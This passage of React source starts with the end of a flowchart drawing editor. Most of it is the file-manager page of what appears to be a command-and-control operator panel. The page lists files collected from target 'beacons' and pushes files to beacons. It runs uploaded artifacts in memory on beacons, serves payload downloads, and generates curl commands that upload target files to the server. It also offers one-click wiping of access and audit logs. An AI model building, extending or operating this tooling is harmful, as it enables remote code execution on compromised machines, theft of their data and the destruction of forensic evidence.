              <span className="flow-tool-label">文字样式</span>
              <button type="button" className="ghost drawing-font-step" aria-label="减小字号" title="减小选中文字字号" onMouseDown={e => e.preventDefault()} onClick={() => adjustFlowFontSize(-FLOW_FONT_STEP)} disabled={!canChangeFont || fontControlValue <= FLOW_FONT_MIN}>A−</button>
              <select className="drawing-font-select" aria-label="文字字号" value={fontControlValue} onChange={e => changeFlowFontSize(Number(e.target.value))} disabled={!canChangeFont}>
                {fontControlOptions.map(size => <option key={size} value={size}>{size}px</option>)}
              </select>
              <button type="button" className="ghost drawing-font-step" aria-label="增大字号" title="增大选中文字字号" onMouseDown={e => e.preventDefault()} onClick={() => adjustFlowFontSize(FLOW_FONT_STEP)} disabled={!canChangeFont || fontControlValue >= FLOW_FONT_MAX}>A＋</button>
              <label className="drawing-color" title="修改选中文字或选中片段的文字颜色">文字颜色<input type="color" aria-label="文字颜色" value={textColorInput} onChange={e => changeFlowTextColor(e.target.value)} disabled={!canStyleText} /></label>
              <button type="button" className="ghost drawing-font-step" aria-label="清除文字颜色" title="清除选中文字或选中片段的文字颜色覆盖" onMouseDown={e => e.preventDefault()} onClick={() => changeFlowTextColor(null)} disabled={!canStyleText}>清除颜色</button>
              <div className="drawing-highlight-picker" ref={highlightMenuRef}>
                <span className="drawing-highlight-label">文字高亮</span>
                <button
                  type="button"
                  className={`drawing-highlight-trigger ${highlightControlValue ? 'colored' : 'none'}`}
                  aria-label="文字高亮"
                  aria-haspopup="listbox"
                  aria-expanded={highlightMenuOpen}
                  title="仅提供预设高亮色；选择后立即应用到当前选中文字或选中文字片段，不支持任意全色域高亮"
                  style={highlightControlValue ? { backgroundColor: highlightControlValue, borderColor: highlightControlValue, color: '#07121c' } : undefined}
                  onMouseDown={e => e.preventDefault()}
                  onClick={() => setHighlightMenuOpen(open => !open)}
                  disabled={!canStyleText}
                >
                  <span className={`drawing-highlight-swatch ${highlightControlValue ? '' : 'none'}`} style={highlightControlValue ? { backgroundColor: highlightControlValue } : undefined} />
                  <span>{highlightControlPreset.label}</span>
                  <span className="drawing-highlight-caret">▾</span>
                </button>
                {highlightMenuOpen && <div className="drawing-highlight-menu" role="listbox" aria-label="文字高亮预设">
                  {FLOW_HIGHLIGHT_PRESETS.map(item => {
                    const selected = highlightControlValue === item.value
                    return <button
                      key={item.value || 'none'}
                      type="button"
                      role="option"
                      aria-selected={selected}
                      data-highlight-value={item.value}
                      className={`drawing-highlight-option ${item.value ? 'colored' : 'none'} ${selected ? 'active' : ''}`}
                      style={item.value ? { backgroundColor: item.value, borderColor: item.value, color: '#07121c' } : undefined}
                      onMouseDown={e => e.preventDefault()}
                      onClick={() => { applyFlowHighlight(item.value || null); setHighlightMenuOpen(false) }}
                    >
                      <span className="drawing-highlight-option-swatch" style={item.value ? { backgroundColor: item.value } : undefined} />
                      <span className="drawing-highlight-option-label">{item.label}</span>
                      <span className="drawing-highlight-option-check">{selected ? '✓' : ''}</span>
                    </button>
                  })}
                </div>}
              </div>
              <label className="drawing-future-font" title="勾选后：当前字号会同步作为之后新建文字、图形节点文字和连线标签的默认字号；不勾选时只修改当前选中对象。">
                <input type="checkbox" checked={applyFutureFont} onChange={e => toggleFutureFont(e.target.checked)} />
                后续新文字沿用此字号
              </label>
              <span className="flow-font-hint">{fontControlHint}</span>
            </div>
            <div className="flow-tool-section flow-tool-options">
              <label className="drawing-color">颜色<input type="color" value={color} onChange={e => setColor(e.target.value)} /></label>
              <label className="drawing-brush">粗细<input type="range" min="1" max="24" value={brush} onChange={e => setBrush(Number(e.target.value))} /><span>{brush}px</span></label>
              <input className="drawing-text-input" value={nodeText} onChange={e => setNodeText(e.target.value)} placeholder="新节点默认文字（可选）" />
              {tool === 'edge' && <input className="drawing-text-input" value={edgeLabel} onChange={e => setEdgeLabel(e.target.value)} placeholder="连线标签（可选）" />}
              <button className="ghost" onClick={undo} disabled={!historyRef.current.past.length} title="Ctrl+Z 撤销">↶ 撤销</button>
              <button className="ghost" onClick={redo} disabled={!historyRef.current.future.length} title="Ctrl+Y 重做">↷ 重做</button>
              <button className="ghost" onClick={editSelection} disabled={!selection}>编辑文字</button>
              <button className="ghost" onClick={deleteSelection} disabled={!selection}>删除选中</button>
              <button className="ghost" onClick={() => zoomFromCenter(1 / 1.15)} title="缩小画布">－ 缩小</button>
              <span className="drawing-zoom-value">{Math.round(zoom * 100)}%</span>
              <button className="ghost" onClick={() => zoomFromCenter(1.15)} title="放大画布">＋ 放大</button>
              <button className="ghost" onClick={resetZoom} title="恢复 100% 并居中">100%</button>
              <button className="ghost" onClick={centerCanvasView}>画布居中</button>
              <button className="ghost danger" onClick={clearCanvas}>清空画布</button>
            </div>
            <div className="flow-toolbar-hint">操作：默认“移动/拖动”工具，按住空白区域拖动画布，按住节点拖动节点；鼠标滚轮直接放大/缩小；Shift + 滚轮左右横移；选择图形 → 点击画布放置 → 直接输入文字（Enter 完成）；把节点拖到画布边缘会自动在对应方向扩展画布，可反复上/下/左/右扩展；选中节点后拖四边蓝色圆点到目标节点即可快速连线，拖右下黄色方块缩放；双击节点或连线可编辑文字；选中文字/节点/连线后可用“文字字号” A− / 下拉框 / A＋ 调整字号，勾选“后续新文字沿用”后新文字、图形文字和连线标签都使用当前字号；Delete 删除选中；Ctrl+Z 撤销 / Ctrl+Y 重做；每秒自动保存</div>
          </div>
          <div className="drawing-title-row"><input value={title} onChange={e => { const value = e.target.value; setTitle(value); titleRef.current = value; markDirty() }} placeholder="流程图 / 拓扑图标题" /><button className="ghost danger" onClick={deleteDrawing} disabled={busy}>删除绘图</button></div>
          <div className="drawing-canvas-wrap" ref={canvasWrapRef}>
            <div className="drawing-canvas-stage" style={{ width: (canvasSize.w + FLOW_CANVAS_MARGIN * 2) * zoom, height: (canvasSize.h + FLOW_CANVAS_MARGIN * 2) * zoom, backgroundSize: `${FLOW_GRID * zoom}px ${FLOW_GRID * zoom}px`, backgroundPosition: `${12 * zoom}px ${12 * zoom}px` }}>
              <canvas ref={canvasRef} tabIndex={-1} width={canvasSize.w} height={canvasSize.h} className="drawing-canvas" style={{ position: 'absolute', left: FLOW_CANVAS_MARGIN * zoom, top: FLOW_CANVAS_MARGIN * zoom, width: canvasSize.w * zoom, height: canvasSize.h * zoom, cursor: tool === 'text' ? 'text' : tool === 'select' ? 'grab' : 'crosshair', backgroundColor: '#000000' }} onPointerDown={startStroke} onPointerMove={moveStroke} onPointerUp={endStroke} onPointerCancel={endStroke} onPointerLeave={endStroke} onDoubleClick={handleDoubleClick} />
              {inlineEdit && <div
                key={`${inlineEdit.kind}:${inlineEdit.id}:${inlineEdit.version || 0}`}
                ref={inlineEditorRef}
                contentEditable
                suppressContentEditableWarning
                className={`flow-inline-editor ${inlineEdit.kind === 'edge' ? 'edge-label' : ''}`}
                style={{
                  left: (FLOW_CANVAS_MARGIN + inlineEdit.left) * zoom,
                  top: (FLOW_CANVAS_MARGIN + inlineEdit.top) * zoom,
                  width: inlineEdit.width * zoom,
                  height: inlineEdit.height * zoom,
                  color: inlineEdit.textColor || inlineEdit.color,
                  fontSize: `${inlineEdit.fontSize * zoom}px`,
                  textAlign: inlineEdit.textAlign,
                }}
                data-placeholder={inlineEdit.kind === 'edge' ? '连线标签' : '输入文字'}
                dangerouslySetInnerHTML={{ __html: inlineEdit.html || '' }}
                onInput={handleInlineInput}
                onMouseUp={handleInlineSelection}
                onKeyUp={handleInlineSelection}
                onSelect={handleInlineSelection}
                onBlur={handleInlineBlur}
                onKeyDown={handleInlineKeyDown}
                onPaste={handleInlinePaste}
                spellCheck={false}
              />}
            </div>
          </div>
          {message && <div className="hint">{message}</div>}
        </div>
      </Panel>
    </div>
    {confirmModal}
  </>
}

function FileManagerPage({ beacons }) {
  const paneActive = usePaneActive()
  const [confirm, confirmModal] = useConfirm()
  const [files, setFiles] = useState([])
  const [tickets, setTickets] = useState([])
  const [settings, setSettings] = useState({ ip_allowlist: ['0.0.0.0/0'], allow_browser_upload: true, payload_download_ip_restricted: true })
  const [dataPlane, setDataPlane] = useState({ status: 'stopped', host: '0.0.0.0', port: 61325, public_host: '', public_url: '', error: '' })
  const [accessLogs, setAccessLogs] = useState([])
  const [accessSearch, setAccessSearch] = useState('')
  const [accessMethodFilter, setAccessMethodFilter] = useState('all')
  const [accessResultFilter, setAccessResultFilter] = useState('all')
  const [accessPage, setAccessPage] = useState(1)
  const [accessPageSize, setAccessPageSize] = useState(DEFAULT_LIST_PAGE_SIZE)
  const [accessPageInput, setAccessPageInput] = useState('1')
  const [dataPlaneForm, setDataPlaneForm] = useState({ host: '0.0.0.0', port: 61325, public_host: '', tls_enabled: false })
  const [ipDraft, setIpDraft] = useState('')
  const [importOpen, setImportOpen] = useState(false)
  const [importText, setImportText] = useState('')
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const [pushArtifact, setPushArtifact] = useState(null)
  const [pushBeacon, setPushBeacon] = useState('')
  const [pushPath, setPushPath] = useState('')
  const [memexecArtifact, setMemexecArtifact] = useState(null)
  const [memexecBeacon, setMemexecBeacon] = useState('')
  const [memexecTimeout, setMemexecTimeout] = useState(60)
  const [memexecArgs, setMemexecArgs] = useState('')
  const [memexecCompress, setMemexecCompress] = useState(true)
  const [memexecBusy, setMemexecBusy] = useState(false)
  const [ticketModal, setTicketModal] = useState(null)
  const [ticketIpDraft, setTicketIpDraft] = useState('')
  const [ticketImportOpen, setTicketImportOpen] = useState(false)
  const [ticketImportText, setTicketImportText] = useState('')
  const emptyTicketForm = { direction: 'upload', max_bytes: 2147483648, max_uses: 1, unlimited_uses: false, ttl_seconds: 3600, unlimited_ttl: false, allowed_ips: [] }
  const [ticketForm, setTicketForm] = useState(emptyTicketForm)
  const auth = () => ({ 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' })
  const onlineBeacons = beacons.filter(item => item.status === 'online')
  const loadAccessLogs = useCallback(async () => {
    try { setAccessLogs((await action('data_plane.access_logs', { limit: 1000 })) || []) } catch { /* keep previous logs */ }
  }, [])
  const clearAccessLogs = async () => {
    if (!accessLogs.length) return
    if (!(await confirm('确认一键清除所有访问日志？该操作不可恢复。'))) return
    try {
      const result = await action('data_plane.access_logs.clear', {})
      setAccessLogs([])
      setMsg(`访问日志已清空：删除 ${result.removed || 0} 条记录`)
    } catch (err) { setMsg(err.message) }
  }
  const load = useCallback(async () => {
    try {
      const [f, t, s, d] = await Promise.all([action('file.artifact.list'), action('file.ticket.list'), action('file.settings.get'), action('data_plane.get')])
      setFiles(f || []); setTickets(t || []); setSettings(s || {}); setDataPlane(d || {})
      setDataPlaneForm({ host: d?.host || '0.0.0.0', port: d?.port || 61325, public_host: d?.public_host || '', tls_enabled: Boolean(d?.tls_enabled) })
    } catch (err) { setMsg(err.message) }
  }, [])
  useEffect(() => { load() }, [load])
  useActivePolling(loadAccessLogs, 10000, paneActive)
  const uploadBrowser = async (file) => {
    if (!file) return
    setBusy(true); setMsg(`上传 ${file.name} …`)
    const uploadError = async (response, label) => {
      if (response.status === 401) {
        throw new Error('认证已失效：Token 或 Web 路径已更新，请重新连接后再上传')
      }
      let detail = ''
      try {
        const text = (await response.text()).trim()
        if (text) detail = ` · ${text.slice(0, 160)}`
      } catch { /* ignore */ }
      throw new Error(`${label}：HTTP ${response.status}${detail}`)
    }
    try {
      const chunkSize = 32 * 1024 * 1024
      if (file.size > 64 * 1024 * 1024) {
        const uploadId = (globalThis.crypto?.randomUUID?.() || `${Date.now()}_${Math.random().toString(16).slice(2)}`).replace(/-/g, '')
        const total = Math.ceil(file.size / chunkSize)
        const fileSha256 = await sha256FileInWorker(file)
        let finalPayload = null
        for (let index = 0; index < total; index += 1) {
          const chunk = file.slice(index * chunkSize, Math.min(file.size, (index + 1) * chunkSize))
          const response = await fetch('/api/file-manager/upload-chunk', {
            method: 'POST',
            credentials: 'same-origin',
            headers: { ...auth(), 'X-Upload-Id': uploadId, 'X-Chunk-Index': String(index), 'X-Chunk-Total': String(total), 'X-File-Name': encodeURIComponent(file.name), 'X-File-SHA256': fileSha256 },
            body: chunk,
          })
          if (!response.ok) await uploadError(response, `分片上传失败（${index + 1}/${total}）`)
          finalPayload = await response.json().catch(() => null)
          if (index === total - 1 && finalPayload && finalPayload.complete === false) {
            throw new Error('分片上传未完成：服务端缺少部分分片')
          }
          setMsg(`分片上传 ${index + 1}/${total} · ${file.name}`)
        }
        if (!finalPayload?.complete) throw new Error('分片上传未返回完成结果')
      } else {
        const response = await fetch('/api/file-manager/upload', {
          method: 'POST',
          credentials: 'same-origin',
          headers: { ...auth(), 'X-File-Name': encodeURIComponent(file.name) },
          body: file,
        })
        if (!response.ok) await uploadError(response, '上传失败')
      }
      setMsg(`已上传到服务端：${file.name} · ${file.size} B`)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const downloadBrowser = async (artifact) => {
    setBusy(true); setMsg(`下载 ${artifact.name} 到浏览器…`)
    try {
      const response = await fetch(`/api/file-manager/files/${encodeURIComponent(artifact.artifact_id)}/download`, { headers: auth(), credentials: 'same-origin' })
      if (response.status === 401) throw new Error('认证已失效：Token 或 Web 路径已更新，请重新连接后再下载')
      if (!response.ok) throw new Error(`下载失败：HTTP ${response.status}`)
      const blob = await response.blob()
      const url = URL.createObjectURL(blob)
      const link = document.createElement('a')
      link.href = url; link.download = artifact.name || 'download.bin'; link.click()
      URL.revokeObjectURL(url)
      setMsg(`已下载到浏览器：${artifact.name}`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const deleteFile = async (artifact) => {
    if (!(await confirm(`删除 ${artifact.name}？`))) return
    setBusy(true); setMsg('')
    try { await action('file.artifact.delete', { artifact_id: artifact.artifact_id }); setMsg(`已删除 ${artifact.name}`); await load() }
    catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const openPush = (artifact) => { setPushArtifact(artifact); setPushBeacon(onlineBeacons[0]?.id || ''); setPushPath(`/tmp/${artifact.name || 'file.bin'}`) }
  const pushToBeacon = async () => {
    if (!pushArtifact || !pushBeacon || !pushPath.trim()) { setMsg('请选择 Beacon 并填写目标路径'); return }
    setBusy(true); setMsg('')
    try {
      const result = await action('file.push', { beacon_id: pushBeacon, artifact_id: pushArtifact.artifact_id, path: pushPath.trim() })
      setMsg(`已下发文件任务：${result.task?.id || ''}`)
      setPushArtifact(null)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const openMemexec = (artifact) => {
    setMemexecArtifact(artifact)
    setMemexecBeacon(onlineBeacons[0]?.id || '')
    setMemexecTimeout(60)
    setMemexecArgs('')
    setMemexecCompress(true)
  }
  const memexecToBeacon = async () => {
    if (!memexecArtifact || !memexecBeacon) { setMsg('请选择 Beacon 后重试'); return }
    setMemexecBusy(true); setMsg('')
    try {
      const artifactName = memexecArtifact.name || memexecArtifact.artifact_id
      const memexecPayload = {
        beacon_id: memexecBeacon,
        artifact_id: memexecArtifact.artifact_id,
        compress: !!memexecCompress,
        timeout: memexecTimeout === '' ? 60 : Number(memexecTimeout),
      }
      if (memexecArgs.trim()) memexecPayload.argv = memexecArgs.trim()
      const result = await action('file.memexec', memexecPayload)
      setMemexecArtifact(null)
      setMsg(`内存执行任务已下发：${result.task?.id || ''}${result.compressed ? '（zlib 压缩传输）' : ''} · ${artifactName}`)
    } catch (err) { setMsg(err.message) } finally { setMemexecBusy(false) }
  }
  const addIp = () => {
    const value = ipDraft.trim()
    if (!value) return
    setSettings(prev => ({ ...prev, ip_allowlist: [...new Set([...(prev.ip_allowlist || []), value])] }))
    setIpDraft('')
  }
  const removeIp = (value) => setSettings(prev => ({ ...prev, ip_allowlist: (prev.ip_allowlist || []).filter(item => item !== value) }))
  const importIps = () => {
    const values = importText.split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
    if (values.length) setSettings(prev => ({ ...prev, ip_allowlist: [...new Set([...(prev.ip_allowlist || []), ...values])] }))
    setImportText(''); setImportOpen(false)
  }
  const openCreateTicket = () => {
    setTicketForm({ ...emptyTicketForm, allowed_ips: [...(settings.ip_allowlist || [])] })
    setTicketIpDraft('')
    setTicketImportOpen(false); setTicketImportText('')
    setTicketModal({ mode: 'create' })
  }
  const openEditTicket = (ticket) => {
    setTicketForm({
      direction: ticket.direction,
      max_bytes: ticket.max_bytes || 2147483648,
      max_uses: Number(ticket.max_uses ?? 1) || 1,
      unlimited_uses: Number(ticket.max_uses ?? 1) === 0,
      ttl_seconds: Number(ticket.expires_at || 0) > 0 ? Math.max(30, Math.round((Number(ticket.expires_at || 0) - Date.now() / 1000))) : 3600,
      unlimited_ttl: Number(ticket.expires_at || 0) === 0,
      allowed_ips: ticket.allowed_ips || [],
    })
    setTicketIpDraft('')
    setTicketImportOpen(false); setTicketImportText('')
    setTicketModal({ mode: 'edit', ticket_id: ticket.id })
  }
  const addTicketIp = () => {
    const value = ticketIpDraft.trim()
    if (!value) return
    setTicketForm(prev => ({ ...prev, allowed_ips: [...new Set([...(prev.allowed_ips || []), value])] }))
    setTicketIpDraft('')
  }
  const removeTicketIp = (value) => setTicketForm(prev => ({ ...prev, allowed_ips: (prev.allowed_ips || []).filter(item => item !== value) }))
  const importTicketIps = () => {
    const values = ticketImportText.split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
    if (values.length) setTicketForm(prev => ({ ...prev, allowed_ips: [...new Set([...(prev.allowed_ips || []), ...values])] }))
    setTicketImportText(''); setTicketImportOpen(false)
  }
  const saveTicket = async () => {
    if (!ticketForm.allowed_ips.length) { setMsg('请至少为这个 Ticket 添加一个允许来源 IP'); return }
    setBusy(true); setMsg('')
    try {
      const payload = { direction: ticketForm.direction, max_bytes: Number(ticketForm.max_bytes), max_uses: ticketForm.unlimited_uses ? 0 : Number(ticketForm.max_uses || 1), ttl_seconds: ticketForm.unlimited_ttl ? 0 : Number(ticketForm.ttl_seconds || 0), allowed_ips: ticketForm.allowed_ips }
      if (ticketModal?.mode === 'edit') {
        await action('file.ticket.update', { ticket_id: ticketModal.ticket_id, ...payload })
        setMsg('Ticket 已更新')
      } else {
        const created = await action('file.ticket.create', payload)
        setMsg(`Ticket 已创建：${created.url || created.url_path || created.ticket_id}`)
      }
      setTicketModal(null); await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const deleteTicket = async (ticket) => {
    if (!(await confirm(`删除 Ticket ${ticket.id}？`))) return
    try { await action('file.ticket.delete', { ticket_id: ticket.id }); setMsg(`Ticket 已删除：${ticket.id}`); await load() }
    catch (err) { setMsg(err.message) }
  }
  const deleteInvalidTickets = async () => {
    if (!(await confirm('移除所有失效传输路径？'))) return
    setBusy(true); setMsg('')
    try {
      const result = await action('file.ticket.delete_invalid', {})
      setMsg(`已移除 ${result.count || 0} 条失效传输路径`)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const ticketCurl = (ticket) => {
    const base = ticket.url || `${window.location.protocol}//${window.location.hostname}:61325${ticket.url_path || ''}`
    if (ticket.direction === 'upload') return `curl -fS -X PUT -H "X-File-Name: <原文件名>" --data-binary @<本地文件> ${shellQuote(base)}`
    return `curl -fL -o "<保存文件名>" ${shellQuote(`${base}<随机文件夹>/<原文件名>.file`)}`
  }
  const copyTicketCurl = async (ticket) => {
    try { await navigator.clipboard.writeText(ticketCurl(ticket)); setMsg('curl 命令已复制') }
    catch { setMsg(ticketCurl(ticket)) }
  }
  const applyDataPlane = async (enabled) => {
    setBusy(true); setMsg('')
    try {
      const result = await action('data_plane.apply', {
        enabled,
        host: dataPlaneForm.host.trim() || '0.0.0.0',
        port: Number(dataPlaneForm.port || 61325),
        public_host: dataPlaneForm.public_host.trim(),
        tls_enabled: Boolean(dataPlaneForm.tls_enabled),
      })
      setDataPlane(result || {})
      setMsg(enabled ? `数据面已开启：${result.public_url || ''}` : '数据面监听已停止')
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const cleanupRuntime = async () => {
    if (!(await confirm('清理过期事件、过期 payload、旧 onboarding 下载，并截断服务端日志？'))) return
    setBusy(true); setMsg('')
    try {
      const result = await action('maintenance.cleanup', { keep_days: 7 })
      setMsg(`清理完成：事件 ${result.events_removed || 0}，payload ${result.payloads_removed || 0}，下载 ${result.downloads_removed || 0}，reservation ${result.reservations_removed || 0}`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }

  const cleanupLogs = async () => {
    if (!(await confirm('单独清理 logs/*.log 审计日志？该操作不可恢复。'))) return
    setBusy(true); setMsg('')
    try {
      const result = await action('maintenance.logs.cleanup', { confirm: true })
      setMsg(`日志清理完成：${result.logs_truncated || 0} 个文件`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }

  const saveSettings = async () => {
    setBusy(true); setMsg('')
    try {
      const saved = await action('file.settings.set', {
        ip_allowlist: settings.ip_allowlist || [],
        allow_browser_upload: !!settings.allow_browser_upload,
        payload_download_ip_restricted: !!settings.payload_download_ip_restricted,
      })
      setSettings(saved); setMsg('文件管理设置已保存')
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }

  const ticketDisplayState = (ticket) => {
    const maxUses = Number(ticket.max_uses ?? 1)
    const usedCount = Number(ticket.used_count ?? (ticket.used ? 1 : 0))
    if (ticket.invalid || (maxUses > 0 && usedCount >= maxUses)) return 'invalid'
    if (usedCount > 0) return 'used'
    return 'success'
  }
  const ticketStatusText = (ticket) => {
    const state = ticketDisplayState(ticket)
    if (state === 'invalid') return '失效'
    if (state === 'success') return '成功'
    const maxUses = Number(ticket.max_uses ?? 1)
    return `已使用 ${Number(ticket.used_count ?? 0)}/${maxUses === 0 ? '∞' : maxUses}`
  }
  const ticketStatusClass = (ticket) => {
    const state = ticketDisplayState(ticket)
    return state === 'invalid' ? 'failed' : state === 'success' ? 'succeeded' : 'waiting'
  }
  const fmtBytes = (value) => {
    const n = Number(value || 0)
    if (n >= 1024 ** 3) return `${(n / 1024 ** 3).toFixed(2)} GB`
    if (n >= 1024 ** 2) return `${(n / 1024 ** 2).toFixed(2)} MB`
    if (n >= 1024) return `${(n / 1024).toFixed(1)} KB`
    return `${n} B`
  }
  const accessKindLabel = (item) => {
    const map = {
      payload_download: '载荷下载',
      payload_miss: '载荷未命中',
      file_download: '文件下载',
      file_upload: '文件上传',
      file_miss: '文件未命中',
      upload_miss: '上传未命中',
      unmatched: '未匹配路由',
      request: '普通请求',
      error: '请求异常',
    }
    return map[item?.kind] || item?.kind || '未知'
  }
  const accessKindClass = (item) => {
    if (Number(item?.status || 0) >= 400) return 'failed'
    if (item?.kind === 'payload_download' || item?.kind === 'file_download' || item?.kind === 'file_upload') return 'succeeded'
    return 'waiting'
  }
  const accessIsMiss = (item) => ['payload_miss', 'file_miss', 'upload_miss', 'unmatched'].includes(item?.kind) || Number(item?.status || 0) >= 400
  const accessIsHit = (item) => !accessIsMiss(item) && Number(item?.status || 0) < 400
  const accessMethodGroup = (method) => {
    const value = String(method || '').toUpperCase()
    return ['GET', 'POST', 'PUT'].includes(value) ? value : 'OTHER'
  }
  const accessStats = {
    total: accessLogs.length,
    hits: accessLogs.filter(accessIsHit).length,
    misses: accessLogs.filter(accessIsMiss).length,
    payloads: accessLogs.filter(item => item.kind === 'payload_download').length,
    transfers: accessLogs.filter(item => item.kind === 'file_download' || item.kind === 'file_upload').length,
  }
  const accessFilterActive = accessSearch.trim() || accessMethodFilter !== 'all' || accessResultFilter !== 'all'
  const filteredAccessLogs = accessLogs.filter(item => {
    if (accessMethodFilter !== 'all' && accessMethodGroup(item.method) !== accessMethodFilter) return false
    if (accessResultFilter === 'hit' && !accessIsHit(item)) return false
    if (accessResultFilter === 'miss' && !accessIsMiss(item)) return false
    if (accessResultFilter === 'payload' && item.kind !== 'payload_download') return false
    if (accessResultFilter === 'transfer' && !['file_download', 'file_upload'].includes(item.kind)) return false
    const keyword = accessSearch.trim().toLowerCase()
    if (keyword) {
      const haystack = [
        item.timestamp, item.client_ip, item.method, item.url, item.path, item.kind, accessKindLabel(item),
        item.reason, item.payload_id, item.payload_name, item.beacon_id, item.artifact_id,
        item.folder, item.filename, item.body_preview, item.user_agent, item.referer,
      ].filter(Boolean).join(' ').toLowerCase()
      if (!haystack.includes(keyword)) return false
    }
    return true
  })
  const accessPageCount = Math.max(1, Math.ceil(filteredAccessLogs.length / accessPageSize))
  const accessCurrentPage = Math.min(Math.max(1, accessPage), accessPageCount)
  const pagedAccessLogs = filteredAccessLogs.slice((accessCurrentPage - 1) * accessPageSize, accessCurrentPage * accessPageSize)
  const jumpAccessPage = (value) => {
    const parsed = Math.floor(Number(value))
    if (!Number.isFinite(parsed)) return
    setAccessPage(Math.min(Math.max(1, parsed), accessPageCount))
  }
  useEffect(() => { setAccessPage(1) }, [accessSearch, accessMethodFilter, accessResultFilter, accessPageSize])
  useEffect(() => { if (accessPage !== accessCurrentPage) setAccessPage(accessCurrentPage) }, [accessPage, accessCurrentPage])
  useEffect(() => { setAccessPageInput(String(accessCurrentPage)) }, [accessCurrentPage])
  return <><div className="page file-manager-page">
    <header className="page-head"><div><div className="eyebrow">ARTIFACT VAULT / 61325 TRANSFER PLANE</div><h1>文件管理<span>_</span></h1><p>管理从目标收集的文件、下发到目标的服务端文件，以及 61325 随机传输路径和来源 IP 白名单。</p></div><div className="quick-buttons"><label className="ghost file-upload-label">{busy ? '处理中…' : '上传文件到服务端'}<input type="file" onChange={e => { const file = e.target.files?.[0]; e.target.value = ''; uploadBrowser(file) }} disabled={busy} /></label><button className="ghost" onClick={cleanupRuntime} disabled={busy}>清理运行数据</button><button className="ghost danger" onClick={cleanupLogs} disabled={busy}>单独清理日志</button><button className="ghost" onClick={() => { load(); loadAccessLogs() }}>刷新</button></div></header>
    {msg && <Banner text={msg} />}
    <Panel title="服务端文件" eyebrow="SERVER ARTIFACTS" right={<span className="micro">{files.length} FILES · MAX 10 VISIBLE</span>}>
      <div className="file-table-scroll">
        <div className="table file-table">
          <div className="tr th"><span>文件名</span><span>来源</span><span>大小</span><span>状态</span><span>操作</span></div>
          {files.map(file => <div className="tr" key={file.artifact_id}><span><strong className="mono file-storage-path" title={`/${file.storage_folder || '—'}/${file.storage_filename || file.name}`}>/{file.storage_folder || '—'}/{file.storage_filename || file.name}</strong></span><span className="mono">{file.beacon_id || file.source || 'browser'}<br />{file.source_ip || '—'}</span><span className="mono">{fmtBytes(file.size)}</span><span><Status status={file.status === 'ready' ? 'succeeded' : 'waiting'} /></span><span className="quick-buttons"><button className="link" onClick={() => downloadBrowser(file)}>下载到浏览器</button><button className="link" onClick={() => openMemexec(file)}>内存执行</button><button className="link" onClick={() => openPush(file)}>下发到 Beacon</button><button className="link danger" onClick={() => deleteFile(file)}>删除</button></span></div>)}
          {!files.length && <div className="empty">文件管理中还没有文件。可以在目标终端执行 download &lt;路径&gt;，或从本页上传。</div>}
        </div>
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="传输路径 Ticket" eyebrow="RANDOM PATHS / 61325" right={<div className="quick-buttons ticket-head-actions"><span className="micro ticket-count">{tickets.length} TICKETS</span><button className="ghost" onClick={openCreateTicket}>＋ 新增 Ticket</button><button className="ghost danger" onClick={deleteInvalidTickets} disabled={busy}>一键移除失效传输路径</button></div>}>
      <div className="hint file-ticket-hint">Ticket 是 61325 文件传输的随机临时路径。它绑定传输方向、文件、Beacon、来源 IP、有效期和大小限制，目标只能按对应随机路径上传或下载文件。错误或过期路径统一返回 401 / 0 字节。</div>
      <div className="table file-table ticket-table">
        <div className="tr th"><span>ID</span><span>方向</span><span>上传 / 下载命令</span><span>白名单</span><span>状态</span><span>操作</span></div>
        {tickets.map(ticket => <div className="tr" key={ticket.id}><span className="mono">{ticket.id}</span><span>{ticket.direction === 'upload' ? '上传' : '下载'}</span><span className="mono ticket-url-cell"><em>{ticket.direction === 'upload' ? '上传命令' : '下载命令'}</em><code className="ticket-curl" title={ticketCurl(ticket)}>{ticketCurl(ticket)}</code></span><span className="mono">{(ticket.allowed_ips || []).join(', ') || '—'}</span><span><span className={`status ${ticketStatusClass(ticket)}`}>{ticketStatusText(ticket)}</span></span><span className="quick-buttons"><button className="link" onClick={() => openEditTicket(ticket)}>编辑</button><button className="link danger" onClick={() => deleteTicket(ticket)}>删除</button><button className="link" onClick={() => copyTicketCurl(ticket)}>复制命令</button></span></div>)}
        {!tickets.length && <div className="empty">还没有文件传输 Ticket。</div>}
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="传输安全设置" eyebrow="61325 ACCESS CONTROL">
      <div className="file-security-panel">
        <div className="file-security-section">
          <div className="file-security-head"><div><strong>来源 IP 白名单</strong><small>默认作用于 61325 的 /f 和 /u 文件传输路径；是否作用于 /p 载荷下载由下方开关决定</small></div><button className="ghost" onClick={() => setImportOpen(true)}>批量导入</button></div>
          <div className="ip-pill-list">{settings.ip_allowlist?.length ? settings.ip_allowlist.map((value, index) => <span className="ip-pill" key={`${value}-${index}`}><code>{value}</code><button onClick={() => removeIp(value)} aria-label={`删除 ${value}`}>×</button></span>) : <span className="empty">尚未设置白名单；Ticket 将绑定发起 Beacon 的来源 IP。</span>}</div>
          <div className="ip-add-row"><input value={ipDraft} onChange={e => setIpDraft(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); addIp() } }} placeholder="CIDR / IP，例如 192.0.2.0/24" /><button className="primary" onClick={addIp}>添加 IP</button></div><div className="hint">0.0.0.0/0 表示允许所有 IPv4。默认勾选载荷下载限制时，/p 也会使用这份白名单。</div>
        </div>
        <div className="file-limit-grid">
          <label className="checkbox-line"><input type="checkbox" checked={!!settings.allow_browser_upload} onChange={e => setSettings({ ...settings, allow_browser_upload: e.target.checked })} /> 允许浏览器上传到服务端</label>
